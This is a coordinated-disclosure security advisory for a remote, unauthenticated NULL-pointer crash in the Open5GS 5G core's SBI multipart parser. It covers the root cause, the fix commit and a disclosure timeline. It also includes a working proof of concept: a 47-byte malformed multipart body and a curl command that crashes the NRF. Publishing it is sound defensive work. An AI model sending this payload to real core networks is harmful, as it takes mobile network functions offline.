# Open5GS SBI multipart parser: remote NULL-pointer dereference (DoS)

A single unauthenticated 47-byte HTTP/2 multipart POST crashes any
SBI-listening Open5GS network function. The trigger is one colon at the start
of a header line.

| | |
|---|---|
| **CVE** | Pending (MITRE to assign) |
| **Vendor / product** | Open5GS (open-source 5G core) |
| **Vulnerability type** | CWE-476 - NULL pointer dereference |
| **Impact** | Remote, unauthenticated denial of service |
| **Severity** | CVSS v3.1 `AV:N/AC:L/PR:N/UI:N/S:U/C:N/I:N/A:H` = **7.5 (High)** |
| **Upstream issue** | https://github.com/open5gs/open5gs/issues/4608 |
| **Fix commit** | `257b57aa072efa7842e8c298a19e219e7050582f` |
| **Reported by** | Sriram Ramachandran, Principal Engineer, A\*STAR |

## Affected and fixed

- **Affected:** all Open5GS releases up to and including **v2.7.7** (the latest
  release, dated 2026-03-15), plus `main` before the fix. The defect is in
  long-standing SBI multipart-parser code. Confirmed on upstream HEAD
  `4630a4a39` (`v2.7.7-47-g4630a4a39`) and reproduced on `v2.7.5`.
- **Fixed in:** commit `257b57aa` on `main` (2026-06-03). It is **not yet in a
  tagged release**: the latest release (v2.7.7) predates the fix, so it will
  first ship in the next release after v2.7.7. Until then, apply the patch or
  build from `main`.

## Summary

The vulnerable code is in `lib/sbi/message.c`, shared across all SBI-listening
NFs; this report tested the NRF. A malformed multipart body whose first header
line begins with `:` makes the multipart parser emit a zero-length header-field
name, which leaves `data->header_field` NULL. The subsequent header-value
callback dereferences it via `ogs_strcasecmp()` (plain libc `strcasecmp`, not
NULL-safe on glibc), crashing the process with SIGSEGV.

## Where

**Crash at:** `lib/sbi/message.c`, function `on_header_value`, line 3190 (and
the matching location at 3195).

**Trigger:** the multipart state machine in `lib/sbi/contrib/multipart_parser.c`
can emit an `on_header_field` callback with `length == 0`. State
`s_header_field_start` at line 152 sets `mark = i;` and falls through into state
`s_header_field`, which at line 164 tests `if (c == ':')` and at line 165 fires
`EMIT_DATA_CB(header_field, buf + mark, i - mark)`. When `:` is the first byte
after the opening boundary's CRLF, `i == mark`, so `length == 0` on the emission.

**Propagation:** `on_header_field` (`message.c:3162`) has an `if (at && length)`
check at line 3171 around the `ogs_strndup` assignment, so zero-length emissions
are silently dropped. `data->header_field` - should be zero-initialised by
`memset(&data, 0, sizeof(data))` in `parse_multipart` (`message.c:3328`,
function entry at 3274) - stays NULL through to the next callback. The next
state-machine emission is the corresponding `on_header_value` (`message.c:3180`)
for the bytes after the colon, which calls
`ogs_strcasecmp(data->header_field, OGS_SBI_CONTENT_TYPE)` at line 3190.
`ogs_strcasecmp` is `#define`d to plain libc `strcasecmp` (see
`lib/core/ogs-strings.h`), which is not NULL-safe on glibc, so leads to SIGSEGV.

## Tested against

Built and crashed `open5gs-nrfd` on Ubuntu 22.04 x86_64 (gcc 11.4) from upstream
HEAD `4630a4a39` (`v2.7.7-47-g4630a4a39`).

## Attacker model

- **Unauthenticated.** Open5GS does not require SBI authentication by default
  (OAuth2 NF-to-NF auth is off by default), so the request needs no credentials.
- **SBI-reachable insider** - universal: any host able to reach an NF's SBI port.
- **UE on the radio** - in deployments **without** control-plane / user-plane
  segregation, a UE can reach the NRF's SBI directly. Common in single-bridge
  testbeds and lab recipes.

## How to reproduce

The 47-byte body (`payload.bin`). The only interesting byte is the `:` at the
start of a header line:

```
--TESTB\r\n
:application/json\r\n
\r\n
body\r\n
--TESTB--\r\n
```

Start the NRF on default config (SBI on `127.0.0.10:7777`), then:

```bash
curl --http2-prior-knowledge \
     -X POST \
     -H 'Content-Type: multipart/related; boundary=--TESTB' \
     --data-binary @payload.bin \
     'http://127.0.0.10:7777/nnrf-nfm/v1/nf-instances/foo'
```

The NRF exits with SIGSEGV (curl reports a connection reset / stream not closed
cleanly). Backtrace (trimmed):

```
Thread 2 "open5gs-nrfd" received signal SIGSEGV
#0  __strcasecmp_l_avx ()
#1  on_header_value (...) at ../lib/sbi/message.c:3190
#2  multipart_parser_execute (...) at ../lib/sbi/contrib/multipart_parser.c:202
#3  parse_multipart (...) at ../lib/sbi/message.c:3330
...
(gdb) frame 1
(gdb) print data->header_field
$1 = 0x0
```

That payload and `curl` command above are the complete proof of concept - no
other code is needed to reproduce the crash.

## Root cause

At `on_header_field` (~line 3162), when the state machine emits a zero-length
field-name callback the `if (at && length)` guard skips the assignment, leaving
`data->header_field` NULL through to the `on_header_value` dereference.

## The fix

Fixed upstream by the maintainer in `257b57aa` ("sbi: reject malformed multipart
header fields"), with defense in depth in `lib/sbi/message.c`:

1. `on_header_field()` now rejects an empty/zero-length field name as a parse
   error (so the malformed input is refused at the source); and
2. `on_header_value()` guards that `data->header_field` is non-NULL before the
   `ogs_strcasecmp()` call (so the dereference cannot occur even if a NULL
   field reaches it).

There is no fixed release yet (v2.7.7 predates the fix). Apply commit
`257b57aa`, build from `main`, or upgrade once the next release after v2.7.7
ships.

## Disclosure timeline

| Date | Event |
|---|---|
| 2026-05-15 | Discovered (source-reading audit). |
| 2026-05-19 / 20 | Reported privately to the maintainer; 90-day coordinated-disclosure terms proposed. |
| 2026-05-20 | Maintainer acknowledged; agreed to coordinated disclosure and the 90-day timeline. |
| 2026-06-03 | Maintainer confirmed, reproduced, and fixed the issue (`257b57aa`, issue #4608). |
| 2026-06-04 | Public advisory. |

## Credit

Sriram Ramachandran, Principal Engineer, A\*STAR (Agency for Science, Technology
and Research), Singapore. Fix by Sukchan Lee (Open5GS maintainer).

## References

- Upstream issue: https://github.com/open5gs/open5gs/issues/4608
- Fix commit: https://github.com/open5gs/open5gs/commit/257b57aa072efa7842e8c298a19e219e7050582f
- Open5GS: https://github.com/open5gs/open5gs
